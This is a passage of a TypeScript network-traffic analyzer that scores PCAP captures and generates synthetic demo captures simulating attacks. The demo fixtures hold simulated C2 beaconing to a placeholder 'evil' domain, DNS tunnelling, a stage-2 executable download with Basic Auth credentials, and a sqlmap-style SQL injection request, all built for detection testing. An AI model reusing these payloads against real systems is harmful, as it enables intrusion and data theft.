        direction: fl.direction,
        dstDomain: fl.resolvedTargetDomain || ipToDomains[fl.dstIp]?.[0],
        protocols: [],
        ports: [],
        flowCount: 0,
        bytesOut: 0,
        bytesIn: 0,
        totalBytes: 0,
        totalPackets: 0,
        suspicious: false,
        reasons: [],
        protoSet: new Set(),
        portSet: new Set(),
        reasonSet: new Set(),
      };
      edgeMap.set(ek, e);
    }
    e.flowCount += 1;
    e.bytesOut += fl.bytesOut;
    e.bytesIn += fl.bytesIn;
    e.totalBytes += fl.totalBytes;
    e.totalPackets += fl.totalPackets;
    e.protoSet.add(fl.appProtocol);
    if (fl.dstPort > 0) e.portSet.add(fl.dstPort);
    if (!e.dstDomain && fl.resolvedTargetDomain) e.dstDomain = fl.resolvedTargetDomain;
    if (fl.suspiciousReasons.length > 0) {
      e.suspicious = true;
      fl.suspiciousReasons.forEach((r) => e!.reasonSet.add(r));
    }
  }
  const edges: PcapDirectedEdge[] = Array.from(edgeMap.values())
    .map(({ protoSet, portSet, reasonSet, ...rest }) => ({
      ...rest,
      protocols: Array.from(protoSet),
      ports: Array.from(portSet).sort((a, b) => a - b),
      reasons: Array.from(reasonSet),
    }))
    .sort((a, b) => (b.suspicious ? 1 : 0) - (a.suspicious ? 1 : 0) || b.totalBytes - a.totalBytes);

  // 7b. 3-Column Sankey Links: Source IP -> Protocol/Port -> Destination IP (Domain)
  const sankeyMap = new Map<string, PcapSankeyLink>();
  for (const fl of flows) {
    if (fl.direction === 'local') continue;
    const svc = fl.dstPort > 0 ? `${fl.appProtocol} :${fl.dstPort}` : fl.appProtocol;
    const dom = ipToDomains[fl.dstIp]?.[0] || fl.resolvedTargetDomain;
    const dstKey = dom && dom !== fl.dstIp ? `${fl.dstIp} (${dom})` : fl.dstIp;
    const sk = `${fl.srcIp}||${svc}||${dstKey}`;
    let link = sankeyMap.get(sk);
    if (!link) {
      link = {
        srcIp: fl.srcIp,
        service: svc,
        dstKey,
        dstIp: fl.dstIp,
        direction: fl.direction,
        bytes: 0,
        packets: 0,
        flows: 0,
        suspicious: false,
      };
      sankeyMap.set(sk, link);
    }
    link.bytes += fl.totalBytes;
    link.packets += fl.totalPackets;
    link.flows += 1;
    if (fl.suspiciousReasons.length > 0) link.suspicious = true;
  }
  const sankeyLinks = Array.from(sankeyMap.values()).sort(
    (a, b) => (b.suspicious ? 1 : 0) - (a.suspicious ? 1 : 0) || b.bytes - a.bytes,
  );

  // 7c. Host Profiles Rollup
  const hostRollup = new Map<
    string,
    {
      ip: string;
      zone: IpZone;
      bytesSent: number;
      bytesRecv: number;
      packetsSent: number;
      packetsRecv: number;
      flowCount: number;
      peers: Set<string>;
      dstPorts: Set<number>;
      protos: Set<string>;
      ja3s: Set<string>;
      isDnsServer: boolean;
    }
  >();
  const ensureHost = (ip: string, zone: IpZone) => {
    let h = hostRollup.get(ip);
    if (!h) {
      h = {
        ip,
        zone,
        bytesSent: 0,
        bytesRecv: 0,
        packetsSent: 0,
        packetsRecv: 0,
        flowCount: 0,
        peers: new Set(),
        dstPorts: new Set(),
        protos: new Set(),
        ja3s: new Set(),
        isDnsServer: false,
      };
      hostRollup.set(ip, h);
    }
    return h;
  };
  for (const fl of flows) {
    const srcH = ensureHost(fl.srcIp, fl.srcZone);
    const dstH = ensureHost(fl.dstIp, fl.dstZone);
    srcH.bytesSent += fl.bytesOut;
    srcH.bytesRecv += fl.bytesIn;
    srcH.packetsSent += fl.packetsOut;
    srcH.packetsRecv += fl.packetsIn;
    srcH.flowCount += 1;
    srcH.peers.add(fl.dstIp);
    if (fl.dstPort > 0) srcH.dstPorts.add(fl.dstPort);
    srcH.protos.add(fl.appProtocol);
    if (fl.ja3) srcH.ja3s.add(fl.ja3);

    dstH.bytesSent += fl.bytesIn;
    dstH.bytesRecv += fl.bytesOut;
    dstH.packetsSent += fl.packetsIn;
    dstH.packetsRecv += fl.packetsOut;
    dstH.flowCount += 1;
    dstH.peers.add(fl.srcIp);
    dstH.protos.add(fl.appProtocol);
    if (fl.dstPort === 53) dstH.isDnsServer = true;
  }

  const hosts: PcapHostSummary[] = Array.from(hostRollup.values())
    .map((h) => {
      const alertInfo = hostAlertMap.get(h.ip);
      const role = h.isDnsServer
        ? 'DNS 服务器'
        : h.zone === 'public'
          ? '公网目标'
          : h.zone === 'private'
            ? '内网主机'
            : h.zone === 'multicast'
              ? '广播/组播'
              : '本地回环';
      return {
        ip: h.ip,
        zone: h.zone,
        role,
        macs: Array.from(hostMacs.get(h.ip) || []),
        domains: ipToDomains[h.ip] || [],
        bytesSent: h.bytesSent,
        bytesRecv: h.bytesRecv,
        totalBytes: h.bytesSent + h.bytesRecv,
        uploadRatio: Number((h.bytesSent / Math.max(1, h.bytesRecv)).toFixed(2)),
        packetsSent: h.packetsSent,
        packetsRecv: h.packetsRecv,
        flowCount: h.flowCount,
        uniquePeers: h.peers.size,
        uniqueDstPorts: h.dstPorts.size,
        protocols: Array.from(h.protos),
        ja3Hashes: Array.from(h.ja3s),
        alertCount: alertInfo?.count || 0,
        riskLevel: (alertInfo?.maxSev || 'clean') as HostSeverity | 'clean',
      };
    })
    .sort((a, b) => b.alertCount - a.alertCount || b.totalBytes - a.totalBytes);

  // 7d. Protocol Breakdown
  const protoAgg = new Map<string, { bytes: number; packets: number; flows: number }>();
  let totalFlowBytesSum = 0;
  for (const fl of flows) {
    totalFlowBytesSum += fl.totalBytes;
    const p = protoAgg.get(fl.appProtocol) || { bytes: 0, packets: 0, flows: 0 };
    p.bytes += fl.totalBytes;
    p.packets += fl.totalPackets;
    p.flows += 1;
    protoAgg.set(fl.appProtocol, p);
  }
  const protocols: PcapProtocolStat[] = Array.from(protoAgg.entries())
    .map(([protocol, v]) => ({
      protocol,
      ...v,
      percentBytes: totalFlowBytesSum > 0 ? Number(((v.bytes / totalFlowBytesSum) * 100).toFixed(1)) : 0,
    }))
    .sort((a, b) => b.bytes - a.bytes);

  // 7e. Time-Series Buckets (48 bins across capture window)
  const startMs = Number.isFinite(minMs) ? minMs : Date.now();
  const endMs = maxMs >= startMs ? maxMs : startMs;
  const durationMs = Math.max(0, endMs - startMs);
  const bucketCount = durationMs > 0 ? Math.min(48, Math.max(12, Math.ceil(durationMs / 1000))) : 1;
  const binSpan = durationMs > 0 ? durationMs / bucketCount : 1000;
  const timeline: PcapTimeBucket[] = Array.from({ length: bucketCount }, (_, i) => ({
    index: i,
    startMs: Math.round(startMs + i * binSpan),
    endMs: Math.round(startMs + (i + 1) * binSpan),
    bytesOutbound: 0,
    bytesInbound: 0,
    bytesInternal: 0,
    totalBytes: 0,
    packets: 0,
  }));
  for (const s of rawPacketSamples) {
    const idx =
      durationMs > 0
        ? Math.min(bucketCount - 1, Math.max(0, Math.floor((s.tsMs - startMs) / binSpan)))
        : 0;
    const b = timeline[idx];
    b.totalBytes += s.bytes;
    b.packets += 1;
    if (s.dir === 'outbound') b.bytesOutbound += s.bytes;
    else if (s.dir === 'inbound') b.bytesInbound += s.bytes;
    else b.bytesInternal += s.bytes;
  }

  // Sort conversations: suspicious first, then by volume
  flows.sort((a, b) => (b.suspiciousReasons.length > 0 ? 1 : 0) - (a.suspiciousReasons.length > 0 ? 1 : 0) || b.totalBytes - a.totalBytes);

  // Overall Verdict & Score
  let riskScore = 0;
  for (const f of findings) {
    if (f.severity === 'critical') riskScore += 32;
    else if (f.severity === 'high') riskScore += 18;
    else if (f.severity === 'medium') riskScore += 9;
    else riskScore += 3;
  }
  riskScore = Math.min(100, riskScore);
  const verdict: PcapAnalysisResult['verdict'] =
    riskScore >= 65 ? 'malicious' : riskScore >= 35 ? 'suspicious' : riskScore >= 12 ? 'caution' : 'clean';
  const verdictLabel =
    verdict === 'malicious'
      ? '高危恶意流量特征'
      : verdict === 'suspicious'
        ? '高度可疑异常流量'
        : verdict === 'caution'
          ? '存在安全风险线索'
          : '流量行为未见明显异常';

  const scaleWarnings: string[] = [];
  if (truncatedFlows) {
    scaleWarnings.push(
      `流表达到单机分析上限 (${MAX_STORED_FLOWS.toLocaleString()} 条双向流)，额外 ${droppedFlowCount.toLocaleString()} 条长尾流仅计入总包/字节与时序统计（建议用 tcpdump BPF 按子网或端口过滤后再深度分析）。`,
    );
  }
  if (droppedDnsCount > 0) {
    scaleWarnings.push(
      `DNS 唯一域名记录超过 ${MAX_DNS_RECORDS.toLocaleString()} 条上限，已省略后续 ${droppedDnsCount.toLocaleString()} 条低频记录。`,
    );
  }
  if (hosts.length >= 80) {
    scaleWarnings.push(
      `当前流量包包含 ${hosts.length.toLocaleString()} 台活跃主机 / ${edges.length.toLocaleString()} 条定向通信边，可视化视图已自动启用「/24 网段聚合 + Top-K 收敛折叠」保障零卡顿。`,
    );
  }

  return {
    id: `pcap_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`,
    fileName,
    analyzedAt: new Date().toISOString(),
    fileSize: rawInput.length,
    sha256,
    containerFormat,
    linkTypeLabel: LINKTYPE_NAMES[primaryLinkType] || `DLT #${primaryLinkType}`,
    totalPackets,
    parsedIpPackets,
    arpPackets,
    totalBytes,
    startMs,
    endMs,
    durationMs,
    truncatedFlows,
    droppedFlowCount,
    scaleWarnings,
    flows,
    edges,
    sankeyLinks,
    hosts,
    protocols,
    timeline,
    dnsRecords,
    tlsSessions,
    httpEvents,
    carvedPayloads,
    findings,
    riskScore,
    verdict,
    verdictLabel,
    ipToDomains,
  };
}

const yieldFrame = () => new Promise<void>((resolve) => setTimeout(resolve, 20));

export async function analyzePcapFileWithProgress(
  file: File,
  onProgress?: (p: AnalysisProgress) => void,
): Promise<PcapAnalysisResult> {
  if (file.size > MAX_BROWSER_FILE_BYTES) {
    const mb = (file.size / (1024 * 1024)).toFixed(1);
    throw new Error(
      `流量包「${file.name}」体积为 ${mb} MB，超过浏览器 80 MB 单机上限。建议先用 tcpdump/editcap 按时间窗或 BPF 过滤切分后再拖入分析。`,
    );
  }
  onProgress?.({ fileName: file.name, fileSize: file.size, stage: '正在读取 PCAP/PCAPNG 二进制数据...', percent: 20 });
  await yieldFrame();
  const bytes = new Uint8Array(await file.arrayBuffer());

  onProgress?.({ fileName: file.name, fileSize: file.size, stage: '正在解码数据包、重建双向会话流与 TLS/DNS/HTTP 协议...', percent: 55 });
  await yieldFrame();
  const res = analyzePcapBytes(file.name, bytes);

  onProgress?.({ fileName: file.name, fileSize: file.size, stage: '流量图谱与 NDR 行为检测完成', percent: 100 });
  return res;
}

/* ============================================================================
   6. Genuine Binary PCAP Demo Generators (100% valid Ethernet+IPv4+TCP/UDP/ICMP PCAP!)
   ============================================================================ */

function ipToBytes(ip: string): number[] {
  return ip.split('.').map((n) => Number(n) & 0xff);
}

function macToBytes(mac: string): number[] {
  return mac.split(':').map((h) => parseInt(h, 16) & 0xff);
}

function buildIpv4Frame(params: {
  srcMac: string;
  dstMac: string;
  srcIp: string;
  dstIp: string;
  proto: number; // 6=TCP, 17=UDP, 1=ICMP
  srcPort?: number;
  dstPort?: number;
  tcpFlags?: number;
  payload?: Uint8Array;
}): Uint8Array {
  const payload = params.payload || new Uint8Array(0);
  const l4Len = params.proto === 6 ? 20 : params.proto === 17 ? 8 : 8;
  const totalLen = 14 + 20 + l4Len + payload.length;
  const buf = new Uint8Array(totalLen);
  const dv = new DataView(buf.buffer);

  // Ethernet II (14B)
  buf.set(macToBytes(params.dstMac), 0);
  buf.set(macToBytes(params.srcMac), 6);
  dv.setUint16(12, 0x0800, false);

  // IPv4 (20B)
  buf[14] = 0x45;
  dv.setUint16(16, 20 + l4Len + payload.length, false);
  buf[22] = 64; // TTL
  buf[23] = params.proto;
  buf.set(ipToBytes(params.srcIp), 26);
  buf.set(ipToBytes(params.dstIp), 30);

  // L4
  const l4 = 34;
  if (params.proto === 6) {
    dv.setUint16(l4, params.srcPort || 0, false);
    dv.setUint16(l4 + 2, params.dstPort || 0, false);
    buf[l4 + 12] = 0x50; // data offset = 20B
    buf[l4 + 13] = params.tcpFlags ?? 0x18;
    dv.setUint16(l4 + 14, 65535, false);
  } else if (params.proto === 17) {
    dv.setUint16(l4, params.srcPort || 0, false);
    dv.setUint16(l4 + 2, params.dstPort || 0, false);
    dv.setUint16(l4 + 4, 8 + payload.length, false);
  } else {
    buf[l4] = 8; // Echo Request
    buf[l4 + 1] = 0;
  }

  if (payload.length > 0) buf.set(payload, l4 + l4Len);
  return buf;
}

function buildDnsPacket(domain: string, qtype: number, responseIp?: string): Uint8Array {
  const labels: number[] = [];
  for (const part of domain.split('.')) {
    labels.push(part.length);
    for (let i = 0; i < part.length; i++) labels.push(part.charCodeAt(i));
  }
  labels.push(0);
  const isResp = Boolean(responseIp);
  const out: number[] = [
    0x12, 0x34, // ID
    isResp ? 0x81 : 0x01, isResp ? 0x80 : 0x00, // Flags
    0x00, 0x01, // QDCOUNT=1
    0x00, isResp ? 0x01 : 0x00, // ANCOUNT
    0x00, 0x00, 0x00, 0x00,
    ...labels,
    (qtype >>> 8) & 0xff, qtype & 0xff,
    0x00, 0x01, // IN
  ];
  if (responseIp) {
    out.push(
      0xc0, 0x0c, // pointer to QNAME at offset 12
      0x00, 0x01, // A
      0x00, 0x01, // IN
      0x00, 0x00, 0x00, 0x3c, // TTL 60
      0x00, 0x04, // RDLENGTH 4
      ...ipToBytes(responseIp),
    );
  }
  return new Uint8Array(out);
}

function buildTlsClientHelloPayload(sni?: string, tlsVer = 0x0303): Uint8Array {
  const exts: number[] = [];
  if (sni) {
    const sniBytes = Array.from(new TextEncoder().encode(sni));
    const listLen = 3 + sniBytes.length;
    const extLen = 2 + listLen;
    exts.push(
      0x00, 0x00, // server_name
      (extLen >>> 8) & 0xff, extLen & 0xff,
      (listLen >>> 8) & 0xff, listLen & 0xff,
      0x00, // host_name
      (sniBytes.length >>> 8) & 0xff, sniBytes.length & 0xff,
      ...sniBytes,
    );
  }
  // supported_groups (0x000a): x25519 (29), secp256r1 (23)
  exts.push(0x00, 0x0a, 0x00, 0x06, 0x00, 0x04, 0x00, 0x1d, 0x00, 0x17);
  // ec_point_formats (0x000b): uncompressed (0)
  exts.push(0x00, 0x0b, 0x00, 0x02, 0x01, 0x00);

  const ciphers = [0x1301, 0x1302, 0xc02f, 0xc030];
  const cipherBytes: number[] = [];
  for (const c of ciphers) cipherBytes.push((c >>> 8) & 0xff, c & 0xff);

  const body: number[] = [
    (tlsVer >>> 8) & 0xff, tlsVer & 0xff,
    ...new Array(32).fill(0x42), // random
    0x00, // session id len
    (cipherBytes.length >>> 8) & 0xff, cipherBytes.length & 0xff,
    ...cipherBytes,
    0x01, 0x00, // compression: null
    (exts.length >>> 8) & 0xff, exts.length & 0xff,
    ...exts,
  ];
  const hsLen = body.length;
  const hs: number[] = [0x01, (hsLen >>> 16) & 0xff, (hsLen >>> 8) & 0xff, hsLen & 0xff, ...body];
  const recLen = hs.length;
  return new Uint8Array([0x16, 0x03, 0x01, (recLen >>> 8) & 0xff, recLen & 0xff, ...hs]);
}

function assembleClassicPcap(records: Array<{ tsMs: number; frame: Uint8Array; origLen?: number }>): Uint8Array {
  let totalSize = 24;
  for (const r of records) totalSize += 16 + r.frame.length;
  const out = new Uint8Array(totalSize);
  const dv = new DataView(out.buffer);
  // Classic PCAP LE global header
  dv.setUint32(0, 0xa1b2c3d4, true);
  dv.setUint16(4, 2, true);
  dv.setUint16(6, 4, true);
  dv.setUint32(16, 65535, true);
  dv.setUint32(20, 1, true); // DLT_EN10MB

  let off = 24;
  for (const r of records) {
    const sec = Math.floor(r.tsMs / 1000);
    const usec = Math.floor((r.tsMs % 1000) * 1000);
    dv.setUint32(off, sec, true);
    dv.setUint32(off + 4, usec, true);
    dv.setUint32(off + 8, r.frame.length, true);
    dv.setUint32(off + 12, r.origLen ?? r.frame.length, true);
    out.set(r.frame, off + 16);
    off += 16 + r.frame.length;
  }
  return out;
}

/** Realistic Demo #1: Compromised internal host with C2 Beacon, Data Exfil, DNS Tunneling, HTTP PE Drop & Lateral SMB Sweep */
export function createDemoAptExfilPcap(): { name: string; bytes: Uint8Array } {
  const baseMs = Date.UTC(2026, 11, 29, 10, 0, 0);
  const recs: Array<{ tsMs: number; frame: Uint8Array; origLen?: number }> = [];
  const enc = new TextEncoder();
  const MAC_WEB = '00:50:56:a1:20:15';
  const MAC_GW = '00:1b:54:c2:01:01';
  const MAC_APP = '00:50:56:a1:20:16';
  const MAC_DNS = '00:50:56:a1:10:10';

  // 1. DNS resolution for C2 & normal domains
  recs.push({
    tsMs: baseMs + 1000,
    frame: buildIpv4Frame({ srcMac: MAC_WEB, dstMac: MAC_DNS, srcIp: '10.10.20.15', dstIp: '10.10.10.10', proto: 17, srcPort: 53100, dstPort: 53, payload: buildDnsPacket('cdn-sync.evil', 1) }),
  });
  recs.push({
    tsMs: baseMs + 1020,
    frame: buildIpv4Frame({ srcMac: MAC_DNS, dstMac: MAC_WEB, srcIp: '10.10.10.10', dstIp: '10.10.20.15', proto: 17, srcPort: 53, dstPort: 53100, payload: buildDnsPacket('cdn-sync.evil', 1, '198.51.100.23') }),
  });

  // 2. DNS Tunneling: 8 high-entropy subdomains under exfil-tun.xyz
  const tunPayloads = [
    '9f3a8c1e7b04d2a681e5f9c2a4d7b01e8c3f1a9b',
    '4b7e2d90c1a5f83e6d12b4a97c0e5f81d3a2c6b4',
    'e1c8a47f209b6d3e5a1c8f4b2d7e90a3c5f1b8d2',
    '7d2b9e4a1f6c803d5e7a2b9c4f1d6e80a3c5b7f9',
    'c5f1a8d2e7b4903c6a2f8d1e4b7c90a5d3f2e8b1',
    '3a9e5c1f7d2b804e6c1a9f3d5b7e208c4f1a6d9e',
    '8f2d4b6a9c1e703f5d8b2a4c6e9f107d3a5c8b2e',
    '6e1c9a3f5d7b208e4a6c1f9d3b5e702a8c4f6d1b',
  ];
  tunPayloads.forEach((sub, idx) => {
    recs.push({
      tsMs: baseMs + 5000 + idx * 4200,
      frame: buildIpv4Frame({ srcMac: MAC_WEB, dstMac: MAC_DNS, srcIp: '10.10.20.15', dstIp: '10.10.10.10', proto: 17, srcPort: 54000 + idx, dstPort: 53, payload: buildDnsPacket(`${sub}.exfil-tun.xyz`, 16) }),
    });
  });

  // 3. Periodic 60s HTTPS C2 Beaconing (7 connections, ~60.0s +- 0.8s jitter, with real TLS SNI + JA3!)
  const tlsC2 = buildTlsClientHelloPayload('cdn-sync.evil', 0x0303);
  for (let i = 0; i < 7; i++) {
    const jitter = (i % 3 - 1) * 650;
    const t = baseMs + 10000 + i * 60000 + jitter;
    const sport = 49100 + i;
    recs.push({ tsMs: t, frame: buildIpv4Frame({ srcMac: MAC_WEB, dstMac: MAC_GW, srcIp: '10.10.20.15', dstIp: '198.51.100.23', proto: 6, srcPort: sport, dstPort: 443, tcpFlags: 0x02 }) });
    recs.push({ tsMs: t + 25, frame: buildIpv4Frame({ srcMac: MAC_GW, dstMac: MAC_WEB, srcIp: '198.51.100.23', dstIp: '10.10.20.15', proto: 6, srcPort: 443, dstPort: sport, tcpFlags: 0x12 }) });
    recs.push({ tsMs: t + 50, frame: buildIpv4Frame({ srcMac: MAC_WEB, dstMac: MAC_GW, srcIp: '10.10.20.15', dstIp: '198.51.100.23', proto: 6, srcPort: sport, dstPort: 443, tcpFlags: 0x18, payload: tlsC2 }), origLen: 1850 });
    recs.push({ tsMs: t + 110, frame: buildIpv4Frame({ srcMac: MAC_GW, dstMac: MAC_WEB, srcIp: '198.51.100.23', dstIp: '10.10.20.15', proto: 6, srcPort: 443, dstPort: sport, tcpFlags: 0x18, payload: enc.encode('TLS_SERVER_ACK') }), origLen: 1240 });
  }

  // 4. Heavy Outbound Asymmetric Data Exfiltration (10.10.20.15 -> 203.0.113.77:8443 without SNI!)
  const tlsNoSni = buildTlsClientHelloPayload(undefined, 0x0303);
  const exfilStart = baseMs + 165000;
  recs.push({ tsMs: exfilStart, frame: buildIpv4Frame({ srcMac: MAC_WEB, dstMac: MAC_GW, srcIp: '10.10.20.15', dstIp: '203.0.113.77', proto: 6, srcPort: 51200, dstPort: 8443, tcpFlags: 0x02 }) });
  recs.push({ tsMs: exfilStart + 30, frame: buildIpv4Frame({ srcMac: MAC_GW, dstMac: MAC_WEB, srcIp: '203.0.113.77', dstIp: '10.10.20.15', proto: 6, srcPort: 8443, dstPort: 51200, tcpFlags: 0x12 }) });
  recs.push({ tsMs: exfilStart + 60, frame: buildIpv4Frame({ srcMac: MAC_WEB, dstMac: MAC_GW, srcIp: '10.10.20.15', dstIp: '203.0.113.77', proto: 6, srcPort: 51200, dstPort: 8443, tcpFlags: 0x18, payload: tlsNoSni }) });
  for (let p = 0; p < 18; p++) {
    recs.push({
      tsMs: exfilStart + 500 + p * 1200,
      frame: buildIpv4Frame({ srcMac: MAC_WEB, dstMac: MAC_GW, srcIp: '10.10.20.15', dstIp: '203.0.113.77', proto: 6, srcPort: 51200, dstPort: 8443, tcpFlags: 0x18, payload: new Uint8Array(64).fill(0xab) }),
      origLen: 14800, // ~266 KB outbound burst
    });
  }
  recs.push({ tsMs: exfilStart + 24000, frame: buildIpv4Frame({ srcMac: MAC_GW, dstMac: MAC_WEB, srcIp: '203.0.113.77', dstIp: '10.10.20.15', proto: 6, srcPort: 8443, dstPort: 51200, tcpFlags: 0x18 }), origLen: 4200 });

  // 5. Cleartext HTTP Stage-2 PE Payload Download + Basic Auth Exposure (carvable into File Analyzer!)
  const httpReq = enc.encode('GET /releases/stage2_beacon.exe HTTP/1.1\r\nHost: 198.51.100.23:8080\r\nUser-Agent: PowerShell/5.1\r\nAuthorization: Basic YWRtaW46U3VwZXJTZWNyZXQxMjM=\r\n\r\n');
  const fakePeHeader = new Uint8Array(96);
  fakePeHeader[0] = 0x4d; fakePeHeader[1] = 0x5a; // MZ
  fakePeHeader.set(enc.encode('This program cannot be run in DOS mode. http://198.51.100.23/c2'), 16);
  const httpRespHdr = enc.encode('HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n\r\n');
  const httpRespFull = new Uint8Array(httpRespHdr.length + fakePeHeader.length);
  httpRespFull.set(httpRespHdr, 0);
  httpRespFull.set(fakePeHeader, httpRespHdr.length);
  recs.push({ tsMs: baseMs + 42000, frame: buildIpv4Frame({ srcMac: MAC_WEB, dstMac: MAC_GW, srcIp: '10.10.20.15', dstIp: '198.51.100.23', proto: 6, srcPort: 52010, dstPort: 8080, tcpFlags: 0x02 }) });
  recs.push({ tsMs: baseMs + 42040, frame: buildIpv4Frame({ srcMac: MAC_WEB, dstMac: MAC_GW, srcIp: '10.10.20.15', dstIp: '198.51.100.23', proto: 6, srcPort: 52010, dstPort: 8080, tcpFlags: 0x18, payload: httpReq }) });
  recs.push({ tsMs: baseMs + 42180, frame: buildIpv4Frame({ srcMac: MAC_GW, dstMac: MAC_WEB, srcIp: '198.51.100.23', dstIp: '10.10.20.15', proto: 6, srcPort: 8080, dstPort: 52010, tcpFlags: 0x18, payload: httpRespFull }), origLen: 48200 });

  // 6. Internal Lateral Movement SMB(445) & RDP(3389) Sweep across 5 internal hosts
  const lateralTargets = ['10.10.20.16', '10.10.20.18', '10.10.20.20', '10.10.20.25', '10.10.20.50'];
  lateralTargets.forEach((tip, idx) => {
    const t = baseMs + 95000 + idx * 1400;
    recs.push({ tsMs: t, frame: buildIpv4Frame({ srcMac: MAC_WEB, dstMac: MAC_APP, srcIp: '10.10.20.15', dstIp: tip, proto: 6, srcPort: 55100 + idx, dstPort: 445, tcpFlags: 0x02 }) });
    recs.push({ tsMs: t + 20, frame: buildIpv4Frame({ srcMac: MAC_APP, dstMac: MAC_WEB, srcIp: tip, dstIp: '10.10.20.15', proto: 6, srcPort: 445, dstPort: 55100 + idx, tcpFlags: 0x12 }) });
    recs.push({ tsMs: t + 40, frame: buildIpv4Frame({ srcMac: MAC_WEB, dstMac: MAC_APP, srcIp: '10.10.20.15', dstIp: tip, proto: 6, srcPort: 55100 + idx, dstPort: 445, tcpFlags: 0x18, payload: enc.encode('SMB2_NEGOTIATE') }), origLen: 4200 });
  });

  // 7. Benign Corporate Background Traffic (github.com, internal DB, DNS)
  recs.push({ tsMs: baseMs + 20000, frame: buildIpv4Frame({ srcMac: MAC_APP, dstMac: MAC_DNS, srcIp: '10.10.20.16', dstIp: '10.10.10.10', proto: 17, srcPort: 53200, dstPort: 53, payload: buildDnsPacket('api.github.com', 1) }) });
  recs.push({ tsMs: baseMs + 20020, frame: buildIpv4Frame({ srcMac: MAC_DNS, dstMac: MAC_APP, srcIp: '10.10.10.10', dstIp: '10.10.20.16', proto: 17, srcPort: 53, dstPort: 53200, payload: buildDnsPacket('api.github.com', 1, '140.82.121.6') }) });
  recs.push({ tsMs: baseMs + 21000, frame: buildIpv4Frame({ srcMac: MAC_APP, dstMac: MAC_GW, srcIp: '10.10.20.16', dstIp: '140.82.121.6', proto: 6, srcPort: 48000, dstPort: 443, tcpFlags: 0x02 }) });
  recs.push({ tsMs: baseMs + 21040, frame: buildIpv4Frame({ srcMac: MAC_APP, dstMac: MAC_GW, srcIp: '10.10.20.16', dstIp: '140.82.121.6', proto: 6, srcPort: 48000, dstPort: 443, tcpFlags: 0x18, payload: buildTlsClientHelloPayload('api.github.com', 0x0303) }), origLen: 2100 });
  recs.push({ tsMs: baseMs + 21200, frame: buildIpv4Frame({ srcMac: MAC_GW, dstMac: MAC_APP, srcIp: '140.82.121.6', dstIp: '10.10.20.16', proto: 6, srcPort: 443, dstPort: 48000, tcpFlags: 0x18 }), origLen: 64500 });
  recs.push({ tsMs: baseMs + 35000, frame: buildIpv4Frame({ srcMac: MAC_APP, dstMac: MAC_DNS, srcIp: '10.10.20.16', dstIp: '10.10.30.12', proto: 6, srcPort: 48120, dstPort: 5432, tcpFlags: 0x18, payload: enc.encode('PG_QUERY') }), origLen: 12800 });
  recs.push({ tsMs: baseMs + 35200, frame: buildIpv4Frame({ srcMac: MAC_DNS, dstMac: MAC_APP, srcIp: '10.10.30.12', dstIp: '10.10.20.16', proto: 6, srcPort: 5432, dstPort: 48120, tcpFlags: 0x18 }), origLen: 86400 });

  return { name: 'apt_exfil_beacon.pcap', bytes: assembleClassicPcap(recs) };
}

/** Realistic Demo #2: Vertical Port Scan + SQLi Web Attack + ICMP Tunnel */
export function createDemoLateralScanPcap(): { name: string; bytes: Uint8Array } {
  const baseMs = Date.UTC(2026, 11, 29, 14, 30, 0);
  const recs: Array<{ tsMs: number; frame: Uint8Array; origLen?: number }> = [];
  const enc = new TextEncoder();
  const MAC_ATK = '00:0c:29:aa:11:99';
  const MAC_SRV = '00:50:56:bb:22:10';

  // Vertical SYN scan against 18 ports on 10.10.20.15
  const scanPorts = [21, 22, 23, 25, 80, 110, 135, 139, 443, 445, 1433, 3306, 3389, 5432, 5985, 6379, 8080, 9200];
  scanPorts.forEach((p, idx) => {
    recs.push({
      tsMs: baseMs + idx * 180,
      frame: buildIpv4Frame({ srcMac: MAC_ATK, dstMac: MAC_SRV, srcIp: '10.10.99.88', dstIp: '10.10.20.15', proto: 6, srcPort: 41000 + idx, dstPort: p, tcpFlags: 0x02 }),
    });
  });

  // SQLi & Webshell HTTP Attack
  const sqliReq = enc.encode("GET /api/users?id=1'%20UNION%20SELECT%20username,password%20FROM%20admins-- HTTP/1.1\r\nHost: web-prod-01.corp.local\r\nUser-Agent: sqlmap/1.8.2\r\n\r\n");
  recs.push({ tsMs: baseMs + 8000, frame: buildIpv4Frame({ srcMac: MAC_ATK, dstMac: MAC_SRV, srcIp: '10.10.99.88', dstIp: '10.10.20.15', proto: 6, srcPort: 43001, dstPort: 80, tcpFlags: 0x18, payload: sqliReq }), origLen: 640 });
  recs.push({ tsMs: baseMs + 8080, frame: buildIpv4Frame({ srcMac: MAC_SRV, dstMac: MAC_ATK, srcIp: '10.10.20.15', dstIp: '10.10.99.88', proto: 6, srcPort: 80, dstPort: 43001, tcpFlags: 0x18, payload: enc.encode('HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{"rows":120}') }), origLen: 18400 });

  // Oversized ICMP Tunnel packets
  for (let i = 0; i < 4; i++) {
    recs.push({
      tsMs: baseMs + 15000 + i * 2500,
      frame: buildIpv4Frame({ srcMac: MAC_SRV, dstMac: MAC_ATK, srcIp: '10.10.20.15', dstIp: '198.51.100.99', proto: 1, payload: new Uint8Array(240).fill(0x58) }),
      origLen: 290,
    });
  }

  return { name: 'lateral_scan_web_attack.pcap', bytes: assembleClassicPcap(recs) };
}

/** Realistic Extreme-Scale Stress Demo #3: 260+ Unique Hosts across Multiple /24 Subnets, 16 Active Sources, Massive Lateral SMB/RDP/SSH Sweep + Public C2 & Exfil */
export function createDemoMegaScanPcap(): { name: string; bytes: Uint8Array } {
  const baseMs = Date.UTC(2026, 11, 30, 8, 0, 0);
  const recs: Array<{ tsMs: number; frame: Uint8Array; origLen?: number }> = [];
  const enc = new TextEncoder();
  const MAC_A = '00:50:56:cc:10:01';
  const MAC_B = '00:50:56:cc:20:02';
  const MAC_GW = '00:1b:54:cc:ff:fe';

  // 1. Primary compromised worm/scanner 10.20.1.99 sweeps 180 internal IPs across THREE /24 subnets (SMB 445 + RDP 3389 + SSH 22)
  const subnets = [
    { prefix: '10.20.10', count: 80, port: 445 },
    { prefix: '10.20.20', count: 60, port: 3389 },
    { prefix: '172.16.88', count: 40, port: 22 },
  ];
  let idx = 0;
  for (const s of subnets) {
    for (let h = 1; h <= s.count; h++) {
      idx++;
      const tip = `${s.prefix}.${h}`;
      const t = baseMs + idx * 140;
      recs.push({
        tsMs: t,
        frame: buildIpv4Frame({ srcMac: MAC_A, dstMac: MAC_B, srcIp: '10.20.1.99', dstIp: tip, proto: 6, srcPort: 40000 + (idx % 20000), dstPort: s.port, tcpFlags: 0x02 }),
      });
      if (h % 4 === 0) {
        recs.push({
          tsMs: t + 18,
